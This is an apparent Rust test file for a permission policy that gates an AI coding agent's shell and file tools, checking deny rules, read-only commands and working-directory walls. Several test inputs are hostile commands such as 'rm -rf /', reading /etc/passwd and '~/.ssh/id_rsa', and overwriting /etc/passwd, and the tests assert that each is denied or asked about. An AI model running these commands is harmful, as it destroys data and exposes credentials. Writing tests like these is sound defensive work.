        ["ads.test", "bad.test", "evil.test"]
    );
}

#[test]
fn a_relative_path_is_judged_where_the_shell_is_now() {
    let policy = make(
        Mode::BypassPermissions,
        Rules {
            deny: &[&format!("Edit(/{CWD}/secrets/**)")],
            ..Rules::default()
        },
    );
    let secrets = Path::new(CWD).join("secrets");
    let write = json!({ "command": "echo x > key.pem" });
    assert!(is_allow(&policy.check("Bash", &write)), "from the root");
    assert!(
        matches!(policy.check_at("Bash", &write, &secrets), Decision::Deny(_)),
        "after a cd into secrets"
    );
    let edit = json!({ "file_path": "key.pem", "old_string": "a", "new_string": "b" });
    assert!(matches!(
        policy.check_at("Edit", &edit, &secrets),
        Decision::Deny(_)
    ));
}

#[test]
fn the_environment_file_is_sealed_even_in_bypass() {
    let mut policy = make(Mode::BypassPermissions, Rules::default());
    let env = Path::new(CWD).join("env.sh");
    policy.seal(&env);
    let denied = |decision: Decision| matches!(decision, Decision::Deny(_));
    assert!(denied(policy.check(
        "Write",
        &json!({ "file_path": env, "content": "export X=1" })
    )));
    assert!(denied(bash(&policy, "echo 'export X=1' >> env.sh")));
    assert!(denied(policy.check_at(
        "Bash",
        &json!({ "command": "echo x > ../env.sh" }),
        &Path::new(CWD).join("sub")
    )));
    assert!(is_allow(&bash(&policy, "cat env.sh")));
}

#[test]
fn a_monitor_script_is_judged_as_a_bash_command() {
    let monitor = |policy: &Policy, command: &str| {
        policy.check(
            "Monitor",
            &json!({ "command": command, "description": "d" }),
        )
    };
    let policy = make(
        Mode::Default,
        Rules {
            allow: &["Bash(tail:*)", "Monitor(npm run watch:*)"],
            deny: &["Bash(rm:*)"],
            ..Rules::default()
        },
    );
    assert!(is_allow(&monitor(&policy, "tail -f log")));
    assert!(is_allow(&monitor(&policy, "npm run watch")));
    assert!(is_deny(&monitor(&policy, "tail -f log; rm -rf /")));
    assert!(is_ask(&monitor(&policy, "curl example.com")));
    // A Monitor rule allows monitors only.
    assert!(is_ask(&bash(&policy, "npm run watch")));
    // Redirects are paths the script writes.
    assert!(is_ask(&monitor(&policy, "tail -f log > /etc/passwd")));
}

#[test]
fn the_rules_of_a_skill_of_the_turn_allow_what_the_mode_asks_and_deny_but_settings_win() {
    let policy = make(
        Mode::Default,
        Rules {
            ask: &["Bash(git push:*)"],
            ..Rules::default()
        },
    );
    let turn = policy.turn_rules(&["Bash(git:*) Edit".into()], &["WebFetch".into()]);
    let check = |tool: &str, input: serde_json::Value| {
        policy.check_turn("s", Mode::Default, tool, &input, Path::new(CWD), &turn)
    };
    assert!(is_allow(&check("Bash", json!({ "command": "git status" }))));
    assert!(is_allow(&check(
        "Edit",
        json!({ "file_path": "/work/app/a.rs" })
    )));
    assert!(is_ask(&check("Bash", json!({ "command": "git push" }))));
    let Decision::Deny(deny) = check("WebFetch", json!({ "url": "https://a.dev" })) else {
        panic!("WebFetch is denied for the turn");
    };
    let reason = deny.reason();
    assert!(
        reason.contains("the skill invoked in this turn"),
        "{reason}"
    );
    let none = policy.turn_rules(&[], &[]);
    assert!(is_ask(&policy.check_turn(
        "s",
        Mode::Default,
        "Bash",
        &json!({ "command": "git commit -m x" }),
        Path::new(CWD),
        &none
    )));
}

// --- Read-only commands ----------------------------------------------------------------------------

#[test]
fn read_only_commands_run_with_no_question_in_every_mode_but_dont_ask_too() {
    for mode in [Mode::Default, Mode::AcceptEdits, Mode::Plan, Mode::DontAsk] {
        let policy = make(mode, Rules::default());
        for command in [
            "git status",
            "git log --oneline -n 5",
            "git diff HEAD~1 -- src",
            "ls -la src",
            "cat Cargo.toml",
            "grep -rn foo src",
            "pwd",
            "echo hi",
            "git status && git diff",
            "timeout 5 cat a",
            "LANG=C ls",
            "cat a | wc -l",
        ] {
            assert!(is_allow(&bash(&policy, command)), "{command} {mode:?}");
        }
    }
}

#[test]
fn a_read_only_command_still_asks_outside_the_working_directories_or_past_a_rule() {
    let policy = make(
        Mode::Default,
        Rules {
            ask: &["Bash(git log:*)", "Read(./secrets/**)"],
            deny: &["Bash(cat .env)", "Read(./private/**)"],
            ..Rules::default()
        },
    );
    for command in [
        "cat /etc/passwd",
        "ls ..",
        "ls /work/app/../other",
        "grep -r token /home/me",
        "git log -n 1",
        "cat secrets/key",
        "cat private/a",
        "cd sub && cat a",
        "git status && npm test",
        "git status; rm -rf x",
        "cat a > out.txt",
        "FOO=bar cat a",
        "xargs cat",
        "cat $FILE",
    ] {
        assert!(!is_allow(&bash(&policy, command)), "{command}");
    }
    assert!(is_deny(&bash(&policy, "cat .env")));
    // An absolute target is known even after a `cd`.
    assert!(is_allow(&bash(&policy, "cd /work/app/sub && git status")));
    assert!(is_allow(&bash(
        &policy,
        "cd /work/app/sub && cat /work/app/a"
    )));
    // A Monitor's script is not free for being read-only.
    assert!(is_ask(
        &policy.check("Monitor", &json!({ "command": "tail -f log" }))
    ));
}

#[test]
fn a_read_only_command_does_not_follow_a_link_out_of_the_working_directories() {
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().canonicalize().unwrap();
    let work = root.join("work");
    let outside = root.join("outside");
    std::fs::create_dir_all(&work).unwrap();
    std::fs::create_dir_all(&outside).unwrap();
    std::os::unix::fs::symlink(&outside, work.join("link")).unwrap();
    let policy = Policy::new(Mode::Default, &work, Some(Path::new(HOME)));
    assert!(is_ask(&bash(&policy, "cat link/secret")));
    assert!(is_ask(&bash(&policy, "ls link")));
    assert!(is_allow(&bash(&policy, "ls")));
    // A pattern may expand to the link.
    assert!(is_ask(&bash(&policy, "cat l*")));
    assert!(is_ask(&bash(&policy, "cat */secret")));
    assert!(is_ask(&bash(&policy, "command cd link && cat secret")));
    std::fs::create_dir(work.join("src")).unwrap();
    std::fs::write(work.join("src/a.rs"), "").unwrap();
    std::fs::write(work.join("src/.env"), "").unwrap();
    assert!(is_allow(&bash(&policy, "cat src/*.rs")));
    assert!(is_ask(&bash(&policy, "cat src/*")));
    assert!(is_ask(&bash(&policy, "cat src/.E*")));
    let mut guarded = Policy::new(Mode::Default, &work, Some(Path::new(HOME)));
    guarded.add_rules(Behavior::Deny, &["Read(./src/.env)".to_owned()]);
    assert!(is_ask(&bash(&guarded, "cat src/*")));
}

// --- defaultMode ----------------------------------------------------------------------------------

#[test]
fn the_most_specific_settings_name_the_default_mode_and_a_project_cannot_bypass() {
    let settings = |mode: &str| json!({ "permissions": { "defaultMode": mode } }).to_string();
    let read = |files: &[(Source, &str)]| {
        let mut policy = make(Mode::Default, Rules::default());
        for (source, mode) in files {
            policy
                .add_settings(*source, Path::new(CWD), &settings(mode))
                .unwrap();
        }
        policy.default_mode()
    };
    assert_eq!(read(&[]), None);
    assert_eq!(read(&[(Source::User, "acceptEdits")]), Some("acceptEdits"));
    assert_eq!(
        read(&[(Source::User, "acceptEdits"), (Source::Local, "plan")]),
        Some("plan")
    );
    assert_eq!(
        read(&[(Source::Local, "plan"), (Source::User, "acceptEdits")]),
        Some("plan"),
        "a user file read after the local one does not win"
    );
    assert_eq!(read(&[(Source::User, "manual")]), Some("default"));
    assert_eq!(
        read(&[(Source::User, "bypassPermissions")]),
        Some("bypassPermissions")
    );
    for source in [Source::Project, Source::Local] {
        for mode in ["bypassPermissions", "auto"] {
            assert_eq!(
                read(&[(Source::User, "plan"), (source, mode)]),
                Some("plan"),
                "{source:?} {mode}"
            );
        }
    }
    assert_eq!(read(&[(Source::User, "yolo")]), None);
}

// --- blockWritesOutsideWorkingDirectories, blockReadsOutsideWorkingDirectories ---------------------

fn walled(mode: Mode, allow: &[&str]) -> Policy {
    let mut policy = make(
        mode,
        Rules {
            allow,
            ..Rules::default()
        },
    );
    let wall = json!({ "permissions": {
        "blockWritesOutsideWorkingDirectories": true,
        "blockReadsOutsideWorkingDirectories": true,
    }});
    policy
        .add_settings(Source::Project, Path::new(CWD), &wall.to_string())
        .unwrap();
    // A later file cannot take it back.
    let off = json!({ "permissions": { "blockWritesOutsideWorkingDirectories": false }});
    policy
        .add_settings(Source::Local, Path::new(CWD), &off.to_string())
        .unwrap();
    policy
}

#[test]
fn the_wall_refuses_file_tools_outside_in_every_mode_whatever_the_rules() {
    for mode in [Mode::Default, Mode::AcceptEdits, Mode::BypassPermissions] {
        let policy = walled(mode, &["Edit", "Read", "Write"]);
        for decision in [
            edit(&policy, "/etc/hosts"),
            edit(&policy, "../other/a"),
            read(&policy, "/etc/passwd"),
            policy.check("Grep", &json!({ "pattern": "x", "path": "/etc" })),
        ] {
            assert!(is_deny(&decision), "{decision:?} {mode:?}");
        }
        let Decision::Deny(deny) = edit(&policy, "/tmp/x") else {
            panic!()
        };
        let reason = deny.reason();
        assert!(reason.starts_with("Writes outside the working directories are blocked"));
        // Settings files are refused inside the working directories too.
        assert!(
            is_deny(&edit(&policy, ".claude/settings.local.json")),
            "{mode:?}"
        );
        assert!(is_deny(&edit(&policy, ".tmrw/tmrw.jsonc")), "{mode:?}");
        assert!(is_allow(&read(&policy, "src/a.rs")), "{mode:?}");
        // A `..` may go through a link the text does not show.
        assert!(is_deny(&edit(&policy, "src/../a.rs")), "{mode:?}");
    }
}

#[test]
fn the_wall_follows_a_dangling_link_to_where_a_write_would_create_its_file() {
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().canonicalize().unwrap();
    let work = root.join("work");
    std::fs::create_dir_all(work.join(".claude")).unwrap();
    std::os::unix::fs::symlink(root.join("outside/new"), work.join("out")).unwrap();
    std::os::unix::fs::symlink(work.join(".claude/settings.json"), work.join("conf")).unwrap();
    let mut policy = Policy::new(Mode::BypassPermissions, &work, Some(Path::new(HOME)));
    let wall = json!({ "permissions": { "blockWritesOutsideWorkingDirectories": true }});
    policy
        .add_settings(Source::Project, &work, &wall.to_string())
        .unwrap();
    let write = |path: &Path| {
        policy.check(
            "Write",
            &json!({ "file_path": path.to_str().unwrap(), "content": "x" }),
        )
    };
    assert!(is_deny(&write(&work.join("out"))));
    assert!(is_deny(&write(&work.join("conf"))));
    assert!(is_allow(&write(&work.join("in.txt"))));
}

#[test]
fn the_wall_asks_for_a_shell_read_outside_even_in_bypass_unless_a_read_rule_allows_it() {
    let bypass = walled(Mode::BypassPermissions, &[]);
    assert!(is_ask(&bash(&bypass, "cat /etc/passwd")));
    assert!(is_ask(&bash(&bypass, "wc -l < /etc/passwd")));
    assert!(is_allow(&bash(&bypass, "cat a")));
    assert!(is_ask(&bash(&bypass, "cat < ~/.ssh/id_rsa")));
    // A write by a shell command is the sandbox's business.
    assert!(is_allow(&bash(&bypass, "echo x > /tmp/out")));
    let allowed = walled(Mode::BypassPermissions, &["Read(//etc/**)"]);
    assert!(is_allow(&bash(&allowed, "wc -l < /etc/passwd")));
    let default = walled(Mode::Default, &[]);
    assert!(is_ask(&bash(&default, "cat /etc/passwd")));
    assert!(is_allow(&bash(&default, "git status")));
}

#[test]
fn lsp_reads_the_file_it_names_as_read_does() {
    let policy = make(
        Mode::Default,
        Rules {
            deny: &["Read(private/**)"],
            ..Rules::default()
        },
    );
    let lsp = |path: &str| {
        policy.check(
            "LSP",
            &json!({ "operation": "hover", "filePath": path, "line": 1, "character": 1 }),
        )
    };
    assert!(is_allow(&lsp("src/a.rs")));
    assert!(is_ask(&lsp("/etc/passwd")));
    assert!(is_deny(&lsp("private/a.rs")));
}

#[test]
fn a_session_in_a_worktree_writes_there_and_nowhere_else() {
    let mut policy = make(Mode::AcceptEdits, Rules::default());
    let worktree = Path::new("/work/app/.claude/worktrees/w");
    policy.enter_worktree("s", worktree);
    let edit_as = |policy: &Policy, session: &str, path: &str| {
        let current = match session {
            "s" => worktree,
            _ => Path::new(CWD),
        };
        let input = json!({ "file_path": path });
        policy.check_for(session, Mode::AcceptEdits, "Edit", &input, current)
    };

    assert!(is_allow(&edit_as(
        &policy,
        "s",
        "/work/app/.claude/worktrees/w/src/a.rs"
    )));
    assert!(
        is_allow(&edit_as(&policy, "s", "src/b.rs")),
        "relative to the worktree"
    );
    assert!(
        is_ask(&edit_as(&policy, "s", "/work/app/src/a.rs")),
        "the launch directory"
    );
    for protected in [
        "/work/app/.claude/worktrees/w/.claude/settings.json",
        "/work/app/.claude/settings.json",
        "/work/app/.claude/worktrees/other/a.rs",
    ] {
        assert!(is_ask(&edit_as(&policy, "s", protected)), "{protected}");
    }
    let turn = policy.turn_rules(&[], &[]);
    let write = json!({ "file_path": "src/c.rs", "content": "" });
    assert!(is_allow(&policy.check_turn(
        "s",
        Mode::AcceptEdits,
        "Write",
        &write,
        worktree,
        &turn
    )));
    // Another session stays where it was launched.
    assert!(is_allow(&edit_as(&policy, "t", "/work/app/src/a.rs")));
    assert!(is_ask(&edit_as(
        &policy,
        "t",
        "/work/app/.claude/worktrees/w/src/a.rs"
    )));

    policy.leave_worktree("s");
    assert!(is_allow(&edit_as(&policy, "t", "/work/app/src/a.rs")));
    let input = json!({ "file_path": "/work/app/src/a.rs" });
    let back = policy.check_for("s", Mode::AcceptEdits, "Edit", &input, Path::new(CWD));
    assert!(is_allow(&back));
}

#[test]
fn the_settings_of_the_group_come_between_the_user_and_the_project() {
    let tree = tempfile::tempdir().unwrap();
    let (user, group) = (tree.path().join("user"), tree.path().join("dev"));
    let project = group.join("app");
    for (dir, file) in [
        (&user, "settings.json"),
        (&group, ".claude/settings.json"),
        (&group, ".tmrw/tmrw.jsonc"),
        (&project, ".claude/settings.json"),
    ] {
        let path = dir.join(file);
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(path, "{}").unwrap();
    }
    let layers = crate::SettingLayers::default().in_group(&group);
    let files = layers.apply(crate::SettingsFiles::read(&project, &user));
    let paths: Vec<_> = files
        .files()
        .iter()
        .map(|file| file.path().to_path_buf())
        .collect();
    assert_eq!(
        paths,
        [
            user.join("settings.json"),
            group.join(".claude/settings.json"),
            group.join(".tmrw/tmrw.jsonc"),
            project.join(".claude/settings.json"),
        ]
    );
    let at_group = layers.apply(crate::SettingsFiles::read(&group, &user));
    assert_eq!(at_group.files().len(), 3, "the folder of the group once");
}
